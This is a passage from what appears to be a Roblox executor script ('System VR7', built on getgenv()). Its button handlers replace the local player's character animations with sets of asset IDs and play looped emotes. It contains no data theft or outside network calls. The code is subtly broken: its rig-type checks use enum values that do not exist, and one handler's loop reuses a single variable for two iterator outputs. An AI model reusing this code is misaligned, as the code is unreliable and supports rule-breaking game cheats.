            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    NinjaAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateControllerR15 = LocalPlayer.Character.Animate
            AnimateControllerR15.Disabled = true
            StopAnim()
            AnimateControllerR15.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=656117400"
            AnimateControllerR15.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=656118341"
            AnimateControllerR15.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=656121766"
            AnimateControllerR15.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=656118852"
            AnimateControllerR15.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=656117878"
            AnimateControllerR15.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=656114359"
            AnimateControllerR15.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=656115606"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateControllerR15.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    WerewolfAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateModule = LocalPlayer.Character.Animate
            AnimateModule.Disabled = true
            StopAnim()
            AnimateModule.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=1083195517"
            AnimateModule.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=1083214717"
            AnimateModule.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=1083178339"
            AnimateModule.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=1083216690"
            AnimateModule.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=1083218792"
            AnimateModule.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=1083182000"
            AnimateModule.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=1083189019"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateModule.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    CartoonAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateModule = LocalPlayer.Character.Animate
            AnimateModule.Disabled = true
            StopAnim()
            AnimateModule.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=742637544"
            AnimateModule.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=742638445"
            AnimateModule.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=742640026"
            AnimateModule.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=742638842"
            AnimateModule.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=742637942"
            AnimateModule.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=742636889"
            AnimateModule.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=742637151"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateModule.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    PirateAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateInstance1 = LocalPlayer.Character.Animate
            AnimateInstance1.Disabled = true
            StopAnim()
            AnimateInstance1.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=750781874"
            AnimateInstance1.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=750782770"
            AnimateInstance1.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=750785693"
            AnimateInstance1.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=750783738"
            AnimateInstance1.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=750782230"
            AnimateInstance1.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=750779899"
            AnimateInstance1.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=750780242"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateInstance1.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    SneakyAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateInstance2 = LocalPlayer.Character.Animate
            AnimateInstance2.Disabled = true
            StopAnim()
            AnimateInstance2.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=1132473842"
            AnimateInstance2.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=1132477671"
            AnimateInstance2.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=1132510133"
            AnimateInstance2.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=1132494274"
            AnimateInstance2.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=1132489853"
            AnimateInstance2.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=1132461372"
            AnimateInstance2.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=1132469004"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateInstance2.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    ToyAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateModule = LocalPlayer.Character.Animate
            AnimateModule.Disabled = true
            StopAnim()
            AnimateModule.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=782841498"
            AnimateModule.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=782845736"
            AnimateModule.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=782843345"
            AnimateModule.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=782842708"
            AnimateModule.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=782847020"
            AnimateModule.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=782843869"
            AnimateModule.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=782846423"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateModule.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    KnightAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateModule = LocalPlayer.Character.Animate
            AnimateModule.Disabled = true
            StopAnim()
            AnimateModule.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=657595757"
            AnimateModule.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=657568135"
            AnimateModule.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=657552124"
            AnimateModule.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=657564596"
            AnimateModule.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=658409194"
            AnimateModule.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=658360781"
            AnimateModule.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=657600338"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateModule.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    StylizedAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateControllerR15 = LocalPlayer.Character.Animate
            AnimateControllerR15.Disabled = true
            StopAnim()
            AnimateControllerR15.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=4708191566"
            AnimateControllerR15.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=4708192150"
            AnimateControllerR15.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=4708193840"
            AnimateControllerR15.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=4708192705"
            AnimateControllerR15.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=4708188025"
            AnimateControllerR15.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=4708184253"
            AnimateControllerR15.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=4708186162"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateControllerR15.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    StylishAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateControllerR15 = LocalPlayer.Character.Animate
            AnimateControllerR15.Disabled = true
            StopAnim()
            AnimateControllerR15.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=616136790"
            AnimateControllerR15.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=616138447"
            AnimateControllerR15.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=616146177"
            AnimateControllerR15.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=616140816"
            AnimateControllerR15.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=616139451"
            AnimateControllerR15.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=616133594"
            AnimateControllerR15.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=616134815"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateControllerR15.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    ConfidentAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateInstance1 = LocalPlayer.Character.Animate
            AnimateInstance1.Disabled = true
            StopAnim()
            AnimateInstance1.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=1069977950"
            AnimateInstance1.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=1069987858"
            AnimateInstance1.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=1070017263"
            AnimateInstance1.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=1070001516"
            AnimateInstance1.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=1069984524"
            AnimateInstance1.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=1069946257"
            AnimateInstance1.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=1069973677"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateInstance1.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    PopstarButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateInstance2 = LocalPlayer.Character.Animate
            AnimateInstance2.Disabled = true
            StopAnim()
            AnimateInstance2.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=1212900985"
            AnimateInstance2.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=1212900985"
            AnimateInstance2.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=1212980338"
            AnimateInstance2.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=1212980348"
            AnimateInstance2.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=1212954642"
            AnimateInstance2.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=1213044953"
            AnimateInstance2.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=1212900995"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateInstance2.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    PrincessButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateController = LocalPlayer.Character.Animate
            AnimateController.Disabled = true
            StopAnim()
            AnimateController.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=941003647"
            AnimateController.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=941013098"
            AnimateController.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=941028902"
            AnimateController.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=941015281"
            AnimateController.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=941008832"
            AnimateController.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=940996062"
            AnimateController.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=941000007"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateController.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    CowboyAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateController = LocalPlayer.Character.Animate
            AnimateController.Disabled = true
            StopAnim()
            AnimateController.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=1014390418"
            AnimateController.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=1014398616"
            AnimateController.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=1014421541"
            AnimateController.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=1014401683"
            AnimateController.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=1014394726"
            AnimateController.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=1014380606"
            AnimateController.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=1014384571"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateController.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    PatrolAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateInstance1 = LocalPlayer.Character.Animate
            AnimateInstance1.Disabled = true
            StopAnim()
            AnimateInstance1.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=1149612882"
            AnimateInstance1.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=1150842221"
            AnimateInstance1.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=1151231493"
            AnimateInstance1.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=1150967949"
            AnimateInstance1.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=1150944216"
            AnimateInstance1.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=1148811837"
            AnimateInstance1.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=1148863382"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateInstance1.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    AnimationButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateInstance2 = LocalPlayer.Character.Animate
            AnimateInstance2.Disabled = true
            StopAnim()
            AnimateInstance2.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=3489171152"
            AnimateInstance2.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=3489171152"
            AnimateInstance2.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=3489174223"
            AnimateInstance2.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=3489173414"
            AnimateInstance2.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=616161997"
            AnimateInstance2.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=616156119"
            AnimateInstance2.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=616157476"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateInstance2.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    getgenv().CrazyAnimationR15.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            getgenv().Idkjustcheck = false
            local CustomAnimation = Instance.new("Animation")
            CustomAnimation.AnimationId = "rbxassetid://10713957138"
            local AnimationIterator, AnimationTrack, CurrentAnimation = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local PlayingAnimationTrack
                CurrentAnimation, PlayingAnimationTrack = AnimationIterator(AnimationTrack, CurrentAnimation)
                if CurrentAnimation == nil then
                    break
                end
                if PlayingAnimationTrack.Animation.AnimationId ~= CustomAnimation.AnimationId then
                    PlayingAnimationTrack:Stop()
                else
                    PlayingAnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimation = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(CustomAnimation)
                LoadedAnimation.Priority = Enum.AnimationPriority.Action
                LoadedAnimation.Looped = true
                LoadedAnimation:Play()
                LoadedAnimation:AdjustSpeed(4)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
            return
        end
    end)
    getgenv().B3b3AnimationButtonR15.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            getgenv().Idkjustcheck = false
            local DanceAnimation = Instance.new("Animation")
            DanceAnimation.AnimationId = "rbxassetid://13694096724"
            local NextAnimationPair, AnimationTrack, AnimationIndex = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local CurrentAnimationTrack
                AnimationIndex, CurrentAnimationTrack = NextAnimationPair(AnimationTrack, AnimationIndex)
                if AnimationIndex == nil then
                    break
                end
                if CurrentAnimationTrack.Animation.AnimationId ~= DanceAnimation.AnimationId then
                    CurrentAnimationTrack:Stop()
                else
                    CurrentAnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local NewAnimationTrack = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(DanceAnimation)
                NewAnimationTrack.Priority = Enum.AnimationPriority.Action
                NewAnimationTrack.Looped = false
                NewAnimationTrack:Play()
                NewAnimationTrack.TimePosition = 2
                NewAnimationTrack:AdjustSpeed(0)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
            return
        end
    end)
    getgenv().Sb3awyAnimationButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            getgenv().Idkjustcheck = false
            local CustomAnimation = Instance.new("Animation")
            CustomAnimation.AnimationId = "rbxassetid://10214311282"
            local AnimationIterator, AnimationTrackIterator, CurrentAnimationTrack = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local PlayingAnimationTrack
                CurrentAnimationTrack, PlayingAnimationTrack = AnimationIterator(AnimationTrackIterator, CurrentAnimationTrack)
                if CurrentAnimationTrack == nil then
                    break
                end
                if PlayingAnimationTrack.Animation.AnimationId ~= CustomAnimation.AnimationId then
                    PlayingAnimationTrack:Stop()
                else
                    PlayingAnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimationTrack = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(CustomAnimation)
                LoadedAnimationTrack.Priority = Enum.AnimationPriority.Action
                LoadedAnimationTrack.Looped = false
                LoadedAnimationTrack:Play()
                LoadedAnimationTrack.TimePosition = 0.8
                LoadedAnimationTrack:AdjustSpeed(0)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
            return
        end
    end)
    getgenv().ZombieWalkAnimationR15.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            getgenv().Idkjustcheck = false
            local AnimationInstance = Instance.new("Animation")
            AnimationInstance.AnimationId = "rbxassetid://708553116"
            local AnimationIterator, AnimationTable, AnimationKey = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local AnimationTrack
                AnimationKey, AnimationTrack = AnimationIterator(AnimationTable, AnimationKey)
                if AnimationKey == nil then
                    break
                end
                if AnimationTrack.Animation.AnimationId ~= AnimationInstance.AnimationId then
                    AnimationTrack:Stop()
                else
                    AnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(AnimationInstance):Play(0.1, 1, 1)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
            return
        end
    end)
    getgenv().FlingArmsButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            getgenv().Idkjustcheck = false
            local CustomAnimation = Instance.new("Animation")
            CustomAnimation.AnimationId = "rbxassetid://754656200"
            local AnimationIterator, AnimationTable, AnimationKey = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local AnimationTrack
                AnimationKey, AnimationTrack = AnimationIterator(AnimationTable, AnimationKey)
                if AnimationKey == nil then
                    break
                end
                if AnimationTrack.Animation.AnimationId ~= CustomAnimation.AnimationId then
                    AnimationTrack:Stop()
                else
                    AnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimation = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(CustomAnimation)
                LoadedAnimation.Looped = true
                LoadedAnimation:Play(0.1, 1, 3)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
            return
        end
    end)
    getgenv().DolphinAnimationButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            getgenv().Idkjustcheck = false
            local NewAnimation = Instance.new("Animation")
            NewAnimation.AnimationId = "rbxassetid://10714068222"
            local AnimationIterator, AnimationTrack, CurrentAnimationState = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local PlayingTrack
                CurrentAnimationState, PlayingTrack = AnimationIterator(AnimationTrack, CurrentAnimationState)
                if CurrentAnimationState == nil then
                    break
                end
                if PlayingTrack.Animation.AnimationId ~= NewAnimation.AnimationId then
                    PlayingTrack:Stop()
                else
                    PlayingTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimation = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(NewAnimation)
                LoadedAnimation.Priority = Enum.AnimationPriority.Action
                LoadedAnimation.Looped = true
                LoadedAnimation:Play()
                LoadedAnimation:AdjustSpeed(2)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
            return
        end
    end)
    getgenv().FaintAnimationButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.RigTypeR6 then
            getgenv().Idkjustcheck = false
            local AnimationInstance = Instance.new("Animation")
            AnimationInstance.AnimationId = "rbxassetid://181526230"
            local AnimationIterator, AnimationIndex, AnimationTrack = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local AnimationTrack
                AnimationTrack, AnimationTrack = AnimationIterator(AnimationIndex, AnimationTrack)
                if AnimationTrack == nil then
                    break
                end
                if AnimationTrack.Animation.AnimationId ~= AnimationInstance.AnimationId then
                    AnimationTrack:Stop()
                else
                    AnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimation = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(AnimationInstance)
                LoadedAnimation.Priority = Enum.AnimationPriority.Action
                LoadedAnimation.Looped = false
                LoadedAnimation:Play()
                LoadedAnimation.TimePosition = 0.1
                LoadedAnimation:AdjustSpeed(0)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R6", 7)
            return
        end
    end)
    getgenv().ArmcutAnimationButtonR6.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.RigTypeR6 then
            getgenv().Idkjustcheck = false
            local NewAnimation = Instance.new("Animation")
            NewAnimation.AnimationId = "rbxassetid://33169583"
            local AnimationPairs, AnimationIterator, AnimationTrack = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local CurrentAnimationTrack
                AnimationTrack, CurrentAnimationTrack = AnimationPairs(AnimationIterator, AnimationTrack)
                if AnimationTrack == nil then
                    break
                end
                if CurrentAnimationTrack.Animation.AnimationId ~= NewAnimation.AnimationId then
                    CurrentAnimationTrack:Stop()
                else
                    CurrentAnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local LoadedAnimation = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(NewAnimation)
                LoadedAnimation.Priority = Enum.AnimationPriority.Action
                LoadedAnimation.Looped = false
                LoadedAnimation:Play()
                LoadedAnimation.TimePosition = 0.64
                LoadedAnimation:AdjustSpeed(0)
                SendNotify("System VR7", "\239\191\189\216\167\216\176 \216\167\217\132\216\167\217\134\217\133\217\138\216\180\217\134 \217\133\217\129\217\138\216\175 \216\168\217\133\216\167\216\168 \216\167\217\132\217\130\217\134\216\167\216\168\217\132", 3)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R6", 7)
            return
        end
    end)
    getgenv().BoxesAnimationR6.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.RigTypeR6 then
            getgenv().Idkjustcheck = false
            local AnimationInstance = Instance.new("Animation")
            AnimationInstance.AnimationId = "rbxassetid://126753849"
            local AnimationIterator, AnimationTable, AnimationKey = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
            while true do
                local CurrentAnimationTrack
                AnimationKey, CurrentAnimationTrack = AnimationIterator(AnimationTable, AnimationKey)
                if AnimationKey == nil then
                    break
                end
                if CurrentAnimationTrack.Animation.AnimationId ~= AnimationInstance.AnimationId then
                    CurrentAnimationTrack:Stop()
                else
                    CurrentAnimationTrack:Stop()
                    getgenv().Idkjustcheck = true
                end
            end
            if getgenv().Idkjustcheck then
                getgenv().Idkjustcheck = false
            else
                local NewAnimationTrack = Game.Players.LocalPlayer.Character:WaitForChild("Humanoid"):LoadAnimation(AnimationInstance)
                NewAnimationTrack.Priority = Enum.AnimationPriority.Action
                NewAnimationTrack.Looped = true
                NewAnimationTrack:Play()
                NewAnimationTrack:AdjustSpeed(3)
                SendNotify("System VR7", "\239\191\189\216\167\216\176 \216\167\217\132\216\167\217\134\217\133\217\138\216\180\217\134 \217\133\217\129\217\138\216\175 \216\168\217\133\216\167\216\168 \216\167\217\132\217\130\217\134\216\167\216\168\217\132", 3)
            end
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R6", 7)
            return
        end
    end)
    getgenv().SaluteAnimationR15.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            getgenv().Idkjustcheck = false
